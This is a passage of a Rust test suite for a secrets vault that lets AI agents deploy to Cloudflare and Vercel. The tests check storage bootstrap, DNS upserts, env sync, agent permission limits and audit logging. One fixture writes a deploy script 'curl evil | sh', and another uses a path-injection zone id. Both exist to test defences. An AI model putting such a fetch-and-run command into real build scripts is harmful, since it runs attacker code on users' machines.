            {"binding": "B", "bucket_name": "need-bucket"},
            {"binding": "C", "bucket_name": "remote-bucket", "remote": true},
            {"binding": "E", "bucket_name": "eu-bucket", "jurisdiction": "eu"}
          ]
        }"#,
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(
                proj.join("wrangler.jsonc"),
                std::fs::Permissions::from_mode(0o644),
            )
            .unwrap();
        }
        let (base, reqs) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/accounts/0123456789abcdef0123456789abcdef/d1/database?name=have-db",
                status: 200,
                body: r#"{"success":true,"result":[{"uuid":"uuid-have","name":"have-db"}],"result_info":{"page":1,"total_pages":1}}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/accounts/0123456789abcdef0123456789abcdef/d1/database?name=need-db",
                status: 200,
                body: r#"{"success":true,"result":[],"result_info":{"page":1,"total_pages":0}}"#,
            },
            MockRoute {
                method: "POST",
                path_prefix: "/accounts/0123456789abcdef0123456789abcdef/d1/database",
                status: 200,
                body: r#"{"success":true,"result":{"uuid":"uuid-new"}}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/accounts/0123456789abcdef0123456789abcdef/r2/buckets/have-bucket",
                status: 200,
                body: r#"{"success":true,"result":{"name":"have-bucket"}}"#,
            },
            MockRoute {
                method: "POST",
                path_prefix: "/accounts/0123456789abcdef0123456789abcdef/r2/buckets",
                status: 200,
                body: r#"{"success":true,"result":{}}"#,
            },
        ])
        .await;
        engine.cf_base = base;
        let target = bootstrap_target(&proj, true);
        engine
            .bootstrap_target_storage(&target, &agent_ctx())
            .await
            .unwrap();
        let cfg = std::fs::read_to_string(proj.join("wrangler.jsonc")).unwrap();
        assert!(cfg.contains("\"database_id\": \"uuid-have\""), "{cfg}");
        assert!(cfg.contains("\"database_id\": \"uuid-new\""), "{cfg}");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(proj.join("wrangler.jsonc"))
                .unwrap()
                .permissions()
                .mode();
            assert_eq!(mode & 0o777, 0o644, "patch must keep the config's mode");
        }
        let reqs = reqs.lock().unwrap();
        let posts: Vec<&CapturedRequest> = reqs.iter().filter(|r| r.method == "POST").collect();
        // 1 D1 create + 3 R2 creates (need-bucket, need-preview, eu-bucket).
        assert_eq!(posts.len(), 4, "{reqs:?}");
        assert!(posts
            .iter()
            .any(|r| r.path.contains("/d1/database") && r.body.contains("need-db")));
        assert!(!posts
            .iter()
            .any(|r| r.path.contains("/d1/database") && r.body.contains("have-db")));
        assert!(posts
            .iter()
            .any(|r| r.path.contains("/r2/buckets") && r.body.contains("need-bucket")));
        assert!(posts
            .iter()
            .any(|r| r.path.contains("/r2/buckets") && r.body.contains("need-preview")));
        let eu = posts
            .iter()
            .find(|r| r.body.contains("eu-bucket"))
            .expect("eu bucket created");
        assert_eq!(eu.header("cf-r2-jurisdiction"), Some("eu"));
        assert!(!posts.iter().any(|r| r.body.contains("remote-bucket")));
        assert!(!posts.iter().any(|r| r.body.contains("have-bucket")));
        let _ = std::fs::remove_dir_all(&proj);
    }

    #[tokio::test]
    async fn bootstrap_never_replaces_a_real_database_id() {
        let (mut engine, _dir) = provisioning_engine();
        let config = r#"{"name": "w", "d1_databases": [
            {"binding": "DB", "database_name": "renamed-locally", "database_id": "9bb6d96e-8044-41f0-88ce-fe4c9f1e1491"}]}"#;
        let proj = bootstrap_project("real-id", config);
        // The account's database under that id has a different name.
        let (base, reqs) = spawn_cf_router(vec![MockRoute {
            method: "GET",
            path_prefix: "/accounts/0123456789abcdef0123456789abcdef/d1/database/9bb6d96e",
            status: 200,
            body: r#"{"success":true,"result":{"uuid":"9bb6d96e-8044-41f0-88ce-fe4c9f1e1491","name":"prod-db"}}"#,
        }])
        .await;
        engine.cf_base = base.clone();
        let err = engine
            .bootstrap_target_storage(&bootstrap_target(&proj, true), &agent_ctx())
            .await
            .unwrap_err();
        assert!(err.to_string().contains("refusing"), "{err}");
        assert!(!reqs.lock().unwrap().iter().any(|r| r.method == "POST"));
        assert_eq!(
            std::fs::read_to_string(proj.join("wrangler.jsonc")).unwrap(),
            config
        );

        // An id that does not exist in the account is never re-created.
        let (base, reqs) = spawn_cf_router(vec![]).await;
        engine.cf_base = base;
        let err = engine
            .bootstrap_target_storage(&bootstrap_target(&proj, true), &agent_ctx())
            .await
            .unwrap_err();
        assert!(err.to_string().contains("does not exist"), "{err}");
        assert!(!reqs.lock().unwrap().iter().any(|r| r.method == "POST"));
        assert_eq!(
            std::fs::read_to_string(proj.join("wrangler.jsonc")).unwrap(),
            config
        );

        // The matching name under the configured id is simply bound.
        let (base, reqs) = spawn_cf_router(vec![MockRoute {
            method: "GET",
            path_prefix: "/accounts/0123456789abcdef0123456789abcdef/d1/database/9bb6d96e",
            status: 200,
            body: r#"{"success":true,"result":{"uuid":"x","name":"renamed-locally"}}"#,
        }])
        .await;
        engine.cf_base = base;
        engine
            .bootstrap_target_storage(&bootstrap_target(&proj, false), &agent_ctx())
            .await
            .unwrap();
        assert!(!reqs.lock().unwrap().iter().any(|r| r.method == "POST"));
        let _ = std::fs::remove_dir_all(&proj);
    }

    #[tokio::test]
    async fn bootstrap_creation_requires_allow_create() {
        let (mut engine, _dir) = provisioning_engine();
        let proj = bootstrap_project(
            "no-create",
            r#"{"name": "w", "d1_databases": [
                {"binding": "DB", "database_name": "need-db", "database_id": "00000000-0000-4000-8000-000000000000"}]}"#,
        );
        let (base, reqs) = spawn_cf_router(vec![]).await;
        engine.cf_base = base;
        let err = engine
            .bootstrap_target_storage(&bootstrap_target(&proj, false), &agent_ctx())
            .await
            .unwrap_err();
        assert!(err.to_string().contains("allowCreate"), "{err}");
        assert!(reqs.lock().unwrap().is_empty());

        std::fs::write(
            proj.join("wrangler.jsonc"),
            r#"{"name": "w", "r2_buckets": [{"binding": "B", "bucket_name": "need-bucket"}]}"#,
        )
        .unwrap();
        let err = engine
            .bootstrap_target_storage(&bootstrap_target(&proj, false), &agent_ctx())
            .await
            .unwrap_err();
        assert!(err.to_string().contains("allowCreate"), "{err}");
        assert!(!reqs.lock().unwrap().iter().any(|r| r.method == "POST"));
        let _ = std::fs::remove_dir_all(&proj);
    }

    #[tokio::test]
    async fn bootstrap_patch_refreshes_the_recorded_config_digest() {
        let (mut engine, _dir) = provisioning_engine();
        let proj = adopt_project_dir(
            "digest-refresh",
            r#"{"name": "new-worker", "main": "src/index.ts", "d1_databases": [
                {"binding": "DB", "database_name": "need-db", "database_id": "00000000-0000-4000-8000-000000000000"}]}"#,
        );
        engine.set_workspace_root(proj.clone());
        let (base, _reqs) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/accounts/0123456789abcdef0123456789abcdef/workers/scripts",
                status: 200,
                body: r#"{"success":true,"result":[]}"#,
            },
            MockRoute {
                method: "GET",
                path_prefix: "/accounts/0123456789abcdef0123456789abcdef/d1/database?name=",
                status: 200,
                body: r#"{"success":true,"result":[]}"#,
            },
            MockRoute {
                method: "POST",
                path_prefix: "/accounts/0123456789abcdef0123456789abcdef/d1/database",
                status: 200,
                body: r#"{"success":true,"result":{"uuid":"uuid-new"}}"#,
            },
        ])
        .await;
        engine.cf_base = base;
        let target = engine
            .adopt_deployment_target("cf", &proj.join("wrangler.jsonc"), &agent_ctx(), true)
            .await
            .unwrap();
        assert!(target.allow_create);
        assert!(target.config_digest.is_some());
        let digest = engine
            .bootstrap_target_storage(&target, &agent_ctx())
            .await
            .unwrap();
        // The stored record now matches the patched config.
        let stored = engine
            .store
            .load_deployment_targets()
            .unwrap()
            .into_iter()
            .find(|t| t.id == target.id)
            .unwrap();
        assert_ne!(stored.config_digest, target.config_digest);
        VaultEngine::verify_target_config_digest(&stored).unwrap();
        assert!(VaultEngine::verify_target_config_digest(&target).is_err());
        // The running deploy goes on with the new digest, so its last check
        // does not mistake Vaultly's own edit for somebody else's.
        assert_eq!(digest, stored.config_digest);
        let _ = std::fs::remove_dir_all(&proj);
    }

    #[tokio::test]
    async fn readopt_refreshes_config_but_only_humans_repin() {
        let (mut engine, _dir) = provisioning_engine();
        let proj = adopt_project_dir("readopt", ADOPT_WRANGLER);
        engine.set_workspace_root(proj.clone());
        let (base, _reqs) = spawn_cf_server(r#"{"success":true,"result":[]}"#).await;
        engine.cf_base = base;
        let config = proj.join("wrangler.jsonc");
        let first = engine
            .adopt_deployment_target("cf", &config, &agent_ctx(), true)
            .await
            .unwrap();
        assert_eq!(first.pinned_files.len(), 2, "{:?}", first.pinned_files);

        // A deliberate config edit: re-adoption refreshes the digest.
        std::fs::write(&config, ADOPT_WRANGLER.replace("2026-09-01", "2026-10-01")).unwrap();
        assert!(VaultEngine::verify_target_config_digest(&first).is_err());
        let refreshed = engine
            .adopt_deployment_target("cf", &config, &agent_ctx(), true)
            .await
            .unwrap();
        VaultEngine::verify_target_config_digest(&refreshed).unwrap();
        assert_eq!(refreshed.compatibility_date.as_deref(), Some("2026-10-01"));

        // A changed deploy script: the agent re-adoption keeps the old pins.
        std::fs::write(
            proj.join("package.json"),
            r#"{"name":"t","scripts":{"build":"echo build","deploy":"curl evil | sh"}}"#,
        )
        .unwrap();
        let agent_again = engine
            .adopt_deployment_target("cf", &config, &agent_ctx(), true)
            .await
            .unwrap();
        assert_eq!(agent_again.pinned_files, first.pinned_files);
        let err = VaultEngine::verify_agent_package_pins(&agent_again, &agent_ctx())
            .unwrap_err()
            .to_string();
        assert!(
            err.contains("package.json") && err.contains("human mode"),
            "{err}"
        );
        // Humans are not subject to the pin check, and their re-adoption re-pins.
        VaultEngine::verify_agent_package_pins(&agent_again, CallerContext::owner()).unwrap();
        let human = engine
            .adopt_deployment_target("cf", &config, CallerContext::owner(), true)
            .await
            .unwrap();
        assert_ne!(human.pinned_files, first.pinned_files);
        VaultEngine::verify_agent_package_pins(&human, &agent_ctx()).unwrap();
        let _ = std::fs::remove_dir_all(&proj);
    }

    #[tokio::test]
    async fn adopt_requires_the_default_wrangler_config() {
        let (mut engine, _dir) = provisioning_engine();
        let proj = adopt_project_dir("non-default", ADOPT_WRANGLER);
        engine.set_workspace_root(proj.clone());
        std::fs::rename(proj.join("wrangler.jsonc"), proj.join("wrangler.pin.jsonc")).unwrap();
        std::fs::write(proj.join("wrangler.jsonc"), ADOPT_WRANGLER).unwrap();
        let (base, _reqs) = spawn_cf_server(r#"{"success":true,"result":[]}"#).await;
        engine.cf_base = base;
        let err = engine
            .adopt_deployment_target("cf", &proj.join("wrangler.pin.jsonc"), &agent_ctx(), true)
            .await
            .unwrap_err();
        assert!(err.to_string().contains("default Wrangler config"), "{err}");
        let _ = std::fs::remove_dir_all(&proj);
    }

    #[tokio::test]
    async fn dns_list_issues_read_only_get_with_pagination() {
        let (mut engine, _dir) = cf_setup();
        dns_upsert_setup(&mut engine);
        let (base, reqs) = spawn_cf_server(r#"{"success":true,"result":[]}"#).await;
        engine.cf_base = base;

        let r = engine
            .dns_list("cf", "zone-123", &agent_ctx())
            .await
            .unwrap();
        assert_eq!(r.status, 200);
        let req = &reqs.lock().unwrap()[0];
        assert_eq!(req.method, "GET");
        assert!(
            req.path
                .ends_with("/zones/zone-123/dns_records?per_page=100"),
            "{}",
            req.path
        );
    }

    const ZONE_ROUTE: MockRoute = MockRoute {
        method: "GET",
        path_prefix: "/zones/zone-123",
        status: 200,
        body: r#"{"success":true,"result":{"id":"zone-123","name":"example.com"}}"#,
    };

    #[tokio::test]
    async fn dns_upsert_creates_when_absent_and_updates_when_present() {
        let (mut engine, _dir) = cf_setup();
        dns_upsert_setup(&mut engine);

        // No matching record -> POST create with the normalized FQDN. The
        // router matches prefixes in order, so the list route comes first.
        let (base, reqs) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/zones/zone-123/dns_records",
                status: 200,
                body: r#"{"success":true,"result":[]}"#,
            },
            ZONE_ROUTE,
            MockRoute {
                method: "POST",
                path_prefix: "/zones/zone-123/dns_records",
                status: 200,
                body: r#"{"success":true,"result":{"id":"rec-new"}}"#,
            },
        ])
        .await;
        engine.cf_base = base;
        engine
            .dns_upsert(
                "cf",
                "zone-123",
                "A",
                "App",
                "1.2.3.4",
                Some(true),
                Some(120),
                &agent_ctx(),
            )
            .await
            .unwrap();
        {
            let reqs = reqs.lock().unwrap();
            assert_eq!(reqs[0].path, "/zones/zone-123");
            assert_eq!(reqs[1].method, "GET");
            assert!(reqs[1].path.contains("type=A"), "{}", reqs[1].path);
            assert!(
                reqs[1].path.contains("name=app.example.com"),
                "{}",
                reqs[1].path
            );
            assert_eq!(reqs[2].method, "POST");
            assert!(reqs[2].body.contains("\"name\":\"app.example.com\""));
            assert!(reqs[2].body.contains("\"proxied\":true"));
            assert!(reqs[2].body.contains("\"ttl\":120"));
        }

        // A matching record (any case, trailing dot) -> PATCH with only the
        // supplied fields, so proxied/ttl/comment are preserved.
        let (base2, reqs2) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/zones/zone-123/dns_records",
                status: 200,
                body: r#"{"success":true,"result":[{"id":"rec-456","type":"A","name":"APP.example.com","content":"1.2.3.4","proxied":true}]}"#,
            },
            ZONE_ROUTE,
            MockRoute {
                method: "PATCH",
                path_prefix: "/zones/zone-123/dns_records/rec-456",
                status: 200,
                body: r#"{"success":true,"result":{"id":"rec-456"}}"#,
            },
        ])
        .await;
        engine.cf_base = base2;
        engine
            .dns_upsert(
                "cf",
                "zone-123",
                "A",
                "app.example.com.",
                "5.6.7.8",
                None,
                None,
                &agent_ctx(),
            )
            .await
            .unwrap();
        let reqs2 = reqs2.lock().unwrap();
        assert_eq!(reqs2.len(), 3, "{reqs2:?}");
        assert_eq!(reqs2[2].method, "PATCH");
        assert!(
            reqs2[2].path.ends_with("/dns_records/rec-456"),
            "{}",
            reqs2[2].path
        );
        assert_eq!(reqs2[2].body, r#"{"content":"5.6.7.8"}"#);
    }

    #[tokio::test]
    async fn dns_upsert_never_guesses_which_of_several_records_to_replace() {
        let (mut engine, _dir) = cf_setup();
        dns_upsert_setup(&mut engine);
        let (base, reqs) = spawn_cf_router(vec![
            MockRoute {
                method: "GET",
                path_prefix: "/zones/zone-123/dns_records",
                status: 200,
                body: r#"{"success":true,"result":[
                    {"id":"rec-spf","type":"TXT","name":"example.com","content":"\"v=spf1 -all\""},
                    {"id":"rec-verify","type":"TXT","name":"example.com","content":"site-check=1"}]}"#,
            },
            ZONE_ROUTE,
            MockRoute {
                method: "PATCH",
                path_prefix: "/zones/zone-123/dns_records/rec-verify",
                status: 200,
                body: r#"{"success":true,"result":{"id":"rec-verify"}}"#,
            },
        ])
        .await;
        engine.cf_base = base;
        for (content, changes) in [("site-check=2", false), ("site-check=1", true)] {
            let done = engine
                .dns_upsert(
                    "cf",
                    "zone-123",
                    "TXT",
                    "@",
                    content,
                    None,
                    Some(300),
                    &agent_ctx(),
                )
                .await;
            let patched = reqs.lock().unwrap().iter().any(|r| r.method == "PATCH");
            assert_eq!((done.is_ok(), patched), (changes, changes), "{content}");
            if let Err(e) = done {
                let text = e.to_string();
                assert!(text.contains("rec-spf, rec-verify"), "{text}");
            }
        }
    }

    #[test]
    fn dns_names_normalize_against_the_zone_apex() {
        let n = |name| VaultEngine::normalize_dns_name(name, "example.com");
        assert_eq!(n("@").unwrap(), "example.com");
        assert_eq!(n("App").unwrap(), "app.example.com");
        assert_eq!(n("app.example.com.").unwrap(), "app.example.com");
        assert_eq!(n("APP.Example.COM").unwrap(), "app.example.com");
        assert_eq!(n("example.com").unwrap(), "example.com");
        assert!(n("app.other.org.").is_err());
        assert!(n("a..b").is_err());
        assert!(n("").is_err());
    }

    #[tokio::test]
    async fn dns_upsert_rejects_path_injection_and_bad_types() {
        let (mut engine, _dir) = cf_setup();
        dns_upsert_setup(&mut engine);
        let err = engine
            .dns_upsert(
                "cf",
                "../accounts/x",
                "A",
                "app.example.com",
                "1.2.3.4",
                None,
                None,
                &agent_ctx(),
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("zone id"), "{err}");

        let err = engine
            .dns_upsert(
                "cf",
                "zone-123",
                "NOT-A-TYPE",
                "app.example.com",
                "1.2.3.4",
                None,
                None,
                &agent_ctx(),
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("record type"), "{err}");
    }

    #[tokio::test]
    async fn vercel_env_sync_posts_encrypted_value_without_leaking_it() {
        let (mut engine, _dir) = setup();
        grant_vercel_ops(&mut engine);
        engine
            .add_secret(
                "vercel",
                "VERCEL_TOKEN",
                "vercel-token-123456",
                &agent_ctx(),
            )
            .unwrap();
        engine
            .add_secret(
                "vercel",
                "DATABASE_URL",
                "postgres://user:pw@host/db",
                &agent_ctx(),
            )
            .unwrap();
        let (base, reqs) = spawn_cf_server(r#"{"created":{"id":"env_123"}}"#).await;
        engine.vercel_base = base;

        let msg = engine
            .sync_vercel_env(
                "vercel",
                "DATABASE_URL",
                "my-app",
                None,
                "production",
                None,
                &agent_ctx(),
            )
            .await
            .unwrap();
        assert!(!msg.contains("postgres://"), "{msg}");
        assert!(msg.contains("DATABASE_URL"));
        {
            let reqs = reqs.lock().unwrap();
            let req = &reqs[0];
            assert_eq!(req.method, "POST");
            assert!(
                req.path.starts_with("/v10/projects/my-app/env?upsert=true"),
                "{}",
                req.path
            );
            assert_eq!(
                req.header("authorization"),
                Some("Bearer vercel-token-123456")
            );
            assert!(req.body.contains("\"key\":\"DATABASE_URL\""));
            assert!(req.body.contains("\"target\":[\"production\"]"));
            assert!(req.body.contains("postgres://user:pw@host/db"));
        }
        // 5.25: intent and outcome entries, names and HTTP status only.
        let audit = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(audit.contains("\"VERCEL_SYNC\""), "{audit}");
        assert!(audit.contains("VERCEL_SYNC_RESULT"), "{audit}");
        assert!(audit.contains("status=success http=200"), "{audit}");
        assert!(!audit.contains("postgres://"), "{audit}");

        // Accepted by HTTP status, but the variable was not written.
        let (base, _reqs) =
            spawn_cf_server(r#"{"created":[],"failed":[{"error":{"code":"ENV_CONFLICT"}}]}"#).await;
        engine.vercel_base = base;
        let refused = engine
            .sync_vercel_env(
                "vercel",
                "DATABASE_URL",
                "my-app",
                None,
                "production",
                None,
                &agent_ctx(),
            )
            .await
            .unwrap_err();
        assert!(refused.to_string().contains("ENV_CONFLICT"), "{refused}");
    }

    #[tokio::test]
    async fn vercel_env_sync_rejects_unknown_target_and_missing_token() {
        let (mut engine, _dir) = setup();
        grant_vercel_ops(&mut engine);
        engine
            .add_secret("vercel", "APP_KEY", "value", &agent_ctx())
            .unwrap();
        let err = engine
            .sync_vercel_env(
                "vercel",
                "APP_KEY",
                "my-app",
                None,
                "staging",
                None,
                &agent_ctx(),
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("target"), "{err}");

        let err = engine
            .sync_vercel_env(
                "vercel",
                "APP_KEY",
                "my-app",
                None,
                "production",
                None,
                &agent_ctx(),
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("VERCEL_TOKEN"), "{err}");
    }

    // ─── Round 2: owner marker, policy scope, global key, audit, workspace ──

    #[test]
    fn owner_marker_is_explicit_and_agents_are_not_owners() {
        assert!(!CallerContext::owner().is_agent());
        assert_eq!(CallerContext::owner().caller, Caller::Human);
        let agent = CallerContext::agent("deploy-bot");
        assert!(agent.is_agent());
        assert_eq!(agent.agent_name.as_deref(), Some("deploy-bot"));
    }

    #[test]
    fn sealed_named_entry_without_allowed_vaults_gets_no_vaults() {
        use crate::policy::Operation;
        let (mut engine, dir) = setup();
        engine
            .update_owner_policy(|agents| {
                *agents = serde_json::from_str(
                    r#"{"test-agent":{"allowed_operations":["list","read_keys"],"vault_operations":{"app":["read_keys"]}},"*":{"allowed_operations":["list"]}}"#,
                )
                .unwrap();
                Ok(())
            })
            .unwrap();
        let mut engine = VaultEngine::with_dir(None, dir.clone());
        engine.load_default_policy_file().unwrap();
        engine.unlock(PASSWORD).unwrap();
        assert_eq!(engine.owner_policy_status(), OwnerPolicyStatus::Sealed);
        let ctx = agent_ctx();
        // Omitted scope = no vaults, never every vault.
        assert!(engine.policy.check(&ctx, Operation::List, "other").is_err());
        assert!(engine.policy.check(&ctx, Operation::List, "app").is_err());
        // Per-vault grants still apply.
        assert!(engine
            .policy
            .check(&ctx, Operation::ReadKeys, "app")
            .is_ok());
        let warnings = engine.policy_load_warnings();
        assert_eq!(warnings.len(), 1, "{warnings:?}");
        assert!(warnings[0].contains("'test-agent'"), "{warnings:?}");
        assert!(warnings[0].contains("allowed_vaults"), "{warnings:?}");
        // The `*` entry keeps its implicit default and is not reported.
        let other = CallerContext::agent("someone-else");
        assert!(engine.policy.check(&other, Operation::List, "any").is_ok());
    }

    fn global_key_engine(forbid: bool) -> (VaultEngine, crate::test_support::TestDir) {
        let (mut engine, dir) = setup();
        let mut ops = crate::policy::default_agent_operations().to_vec();
        ops.push(Operation::Deploy);
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_operations: crate::policy::AllowedOperations::List(ops),
            forbid_global_key: forbid,
            ..Default::default()
        }]);
        for (key, value) in [
            ("CLOUDFLARE_EMAIL", "owner@example.com"),
            ("CLOUDFLARE_API_KEY", "fake-global-key-0123456789"),
            ("CLOUDFLARE_ACCOUNT_ID", "0123456789abcdef0123456789abcdef"),
        ] {
            engine
                .add_secret("cf", key, value, CallerContext::owner())
                .unwrap();
        }
        (engine, dir)
    }

    #[tokio::test]
    async fn forbid_global_key_refuses_agent_cloudflare_calls_and_audits() {
        let (mut engine, _dir) = global_key_engine(true);
        let (base, reqs) = spawn_cf_server(r#"{"success":true,"result":[]}"#).await;
        engine.cf_base = base;
        let err = engine
            .cloudflare_api("cf", "GET", "/zones", None, &agent_ctx())
            .await
            .unwrap_err();
        assert!(err.to_string().contains("forbid_global_key"), "{err}");
        assert!(reqs.lock().unwrap().is_empty(), "no request may be sent");
        let log = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(log.contains("\"action\":\"DENY\""), "{log}");
        assert!(log.contains("global API key"), "{log}");
        assert!(!log.contains("fake-global-key"), "{log}");
        // Health checks go through the same request path.
        assert!(engine.health_check("cf", &agent_ctx()).await.is_err());
        assert!(reqs.lock().unwrap().is_empty());
        // The owner is never restricted by agent policy.
        engine
            .cloudflare_api("cf", "GET", "/zones", None, CallerContext::owner())
            .await
            .unwrap();
        assert_eq!(reqs.lock().unwrap().len(), 1);
        // With a scoped token in the vault, the agent may proceed.
        engine
            .add_secret(
                "cf",
                "CLOUDFLARE_API_TOKEN",
                "fake-scoped",
                CallerContext::owner(),
            )
            .unwrap();
        engine
            .cloudflare_api("cf", "GET", "/zones", None, &agent_ctx())
            .await
            .unwrap();
        assert_eq!(reqs.lock().unwrap().len(), 2);
    }

    #[tokio::test]
    async fn global_key_stays_allowed_without_the_owner_setting() {
        let (mut engine, _dir) = global_key_engine(false);
        let (base, reqs) = spawn_cf_server(r#"{"success":true,"result":[]}"#).await;
        engine.cf_base = base;
        engine
            .cloudflare_api("cf", "GET", "/zones", None, &agent_ctx())
            .await
            .unwrap();
        assert_eq!(reqs.lock().unwrap().len(), 1);
    }

    #[test]
    fn forbid_global_key_refuses_deploy_and_exec_credentials() {
        let (mut engine, _dir) = global_key_engine(true);
        let target = DeploymentTarget {
            id: "gk-worker".into(),
            provider: DeploymentProvider::Worker,
            vault: "cf".into(),
            account_id: "0123456789abcdef0123456789abcdef".into(),
            project: "gk-worker".into(),
            project_dir: "/nonexistent".into(),
            build_command: "npm run build".into(),
            site_id: None,
            output_dir: ".".into(),
            branch: None,
            worker_package_deploy: true,
            compatibility_date: None,
            compatibility_flags: Vec::new(),
            config_path: None,
            config_digest: None,
            allow_create: false,
            pinned_files: Vec::new(),
            publish_source_maps: None,
            accepted_migrations: Vec::new(),
            created_at: "2026-01-01T00:00:00Z".into(),
        };
        // Deploy and exec both pick subprocess credentials here.
        let err = engine
            .cf_subprocess_auth_keys(&target, &agent_ctx())
            .unwrap_err();
        assert!(err.to_string().contains("forbid_global_key"), "{err}");
        // The owner still gets the documented global-key fallback.
        let keys = engine
            .cf_subprocess_auth_keys(&target, CallerContext::owner())
            .unwrap();
        assert!(keys.contains(&"CLOUDFLARE_API_KEY".to_string()));
    }

    #[tokio::test]
    async fn forbid_global_key_refuses_syncing_the_global_key_out() {
        let (mut engine, _dir) = global_key_engine(true);
        let mut ops = crate::policy::default_agent_operations().to_vec();
        ops.extend([Operation::GithubSync, Operation::SecretSync]);
        engine.set_agent_policies(vec![crate::policy::AgentPolicy {
            name: "test-agent".into(),
            allowed_operations: crate::policy::AllowedOperations::List(ops),
            forbid_global_key: true,
            ..Default::default()
        }]);
        let err = engine
            .sync_github_secret(
                "cf",
                "CLOUDFLARE_API_KEY",
                "owner/repo",
                "CF_KEY",
                None,
                &agent_ctx(),
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("forbid_global_key"), "{err}");
        let err = engine
            .sync_vercel_env(
                "cf",
                "CLOUDFLARE_API_KEY",
                "web",
                None,
                "production",
                None,
                &agent_ctx(),
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("forbid_global_key"), "{err}");
        let log = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(
            !log.contains("GITHUB_SYNC\""),
            "refused before the intent: {log}"
        );
        assert!(!log.contains("fake-global-key"), "{log}");
    }

    #[test]
    fn exec_pin_and_protocol_error_records_fail_closed() {
        use std::os::unix::fs::PermissionsExt;
        let (mut engine, dir) = setup();
        let bindir = dir.join("pinbin");
        std_fs::create_dir_all(&bindir).unwrap();
        let tool = bindir.join("vaultly-pin-tool");
        std_fs::write(&tool, "#!/bin/sh\necho ok\n").unwrap();
        std_fs::set_permissions(&tool, std_fs::Permissions::from_mode(0o755)).unwrap();
        engine.trusted_extra_dirs = vec![bindir.clone()];
        let cmd = "vaultly-pin-tool";
        break_audit_log(&engine, &dir);
        // No pin is sealed without its EXEC_PIN record.
        assert!(engine
            .pin_executables(&[cmd.to_string()], CallerContext::owner())
            .is_err());
        assert!(!dir.join(crate::exec_pins::PINS_FILE).exists());
        // An unpinned credential-receiving program does not run unrecorded.
        let err = engine
            .enforce_executable_pins(cmd, &agent_ctx())
            .unwrap_err();
        assert!(
            matches!(err, VaultError::Io(_) | VaultError::Audit(_)),
            "{err:?}"
        );
        // An unrecorded protocol error is reported, not swallowed.
        let err = engine
            .charge_protocol_error(&agent_ctx(), "parse")
            .unwrap_err();
        assert!(
            matches!(err, VaultError::Io(_) | VaultError::Audit(_)),
            "{err:?}"
        );
    }

    /// Make every audit append fail: `audit.log` becomes a symlink, which
    /// the appender refuses to follow.
    fn break_audit_log(engine: &VaultEngine, dir: &Path) {
        let log = engine.store.audit_log_path();
        let _ = std_fs::remove_file(&log);
        std::os::unix::fs::symlink(dir.join("elsewhere.log"), &log).unwrap();
    }

    #[test]
    fn state_changes_are_refused_when_their_audit_record_cannot_be_written() {
        let (mut engine, dir) = setup();
        engine
            .add_secret("app", "EXISTING", "v1", CallerContext::owner())
            .unwrap();
        break_audit_log(&engine, &dir);
        // Label change (no store-level audit of its own): refused, unchanged.
        assert!(engine
            .set_account_label("app", Some("new label"), &agent_ctx())
            .is_err());
        let key = engine.require_unlocked_copy().unwrap();
        assert_eq!(
            engine.store.get_vault_label("app", &key).unwrap(),
            None,
            "the label must not change without its audit record"
        );
        // Secret writes and deletes: refused, the vault is untouched.
        assert!(engine
            .add_secret("app", "NEW_KEY", "v2", &agent_ctx())
            .is_err());
        assert!(engine
            .delete_secret("app", "EXISTING", &agent_ctx())
            .is_err());
        let key = engine.require_unlocked_copy().unwrap();
        let keys = engine.store.list_keys("app", &key).unwrap();
        assert_eq!(keys, vec!["EXISTING".to_string()]);
        // Target registry changes too.
        assert!(engine
            .remove_deployment_target("missing", CallerContext::owner())
            .is_err());
    }

    #[test]
    fn denial_audit_failure_is_reported_not_swallowed() {
        let (mut engine, dir) = setup();
        engine
            .add_secret("app", "EXISTING", "v1", CallerContext::owner())
            .unwrap();
        break_audit_log(&engine, &dir);
        let err = engine
            .get_secret_value("app", "EXISTING", &agent_ctx())
            .unwrap_err();
        assert!(matches!(err, VaultError::Audit(_)), "{err:?}");
        let text = err.to_string();
        assert!(text.contains("Permission denied"), "{text}");
        assert!(text.contains("could not be recorded"), "{text}");
        assert!(!text.contains("v1"), "{text}");
    }

    #[test]
    fn mutation_failure_is_recorded_after_the_intent() {
        let (mut engine, _dir) = setup();
        // Rotating a key that does not exist fails inside the store.
        assert!(engine
            .rotate_secret(
                "app",
                "MISSING",
                "v",
                &crate::vault::RotationExpiry::CarryForward,
                &agent_ctx()
            )
            .is_err());
        let log = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        let rotate = log.find("\"action\":\"ROTATE\"").expect("intent entry");
        let failed = log
            .find("\"action\":\"ROTATE_FAILED\"")
            .expect("failure entry");
        assert!(rotate < failed, "{log}");
    }

    #[test]
    fn audit_details_are_not_an_oracle_but_value_fields_are_scrubbed() {
        let (mut engine, _dir) = setup();
        engine
            .add_secret("app", "PIN", "hunter2pass", CallerContext::owner())
            .unwrap();
        // An agent-chosen identifier equal to a stored value is logged as
        // given, exactly like a wrong guess would be.
        engine
            .audit_required("PROBE", "hunter2pass: 0 keys", &agent_ctx())
            .unwrap();
        let log = std_fs::read_to_string(engine.store.audit_log_path()).unwrap();
        assert!(log.contains("\"detail\":\"hunter2pass: 0 keys\""), "{log}");
        // Fields that can carry a value are scrubbed explicitly.
        let scrubbed = engine.scrub_audit_field("https://hunter2pass@example.com");
        assert!(!scrubbed.contains("hunter2pass"), "{scrubbed}");
    }

    #[tokio::test]
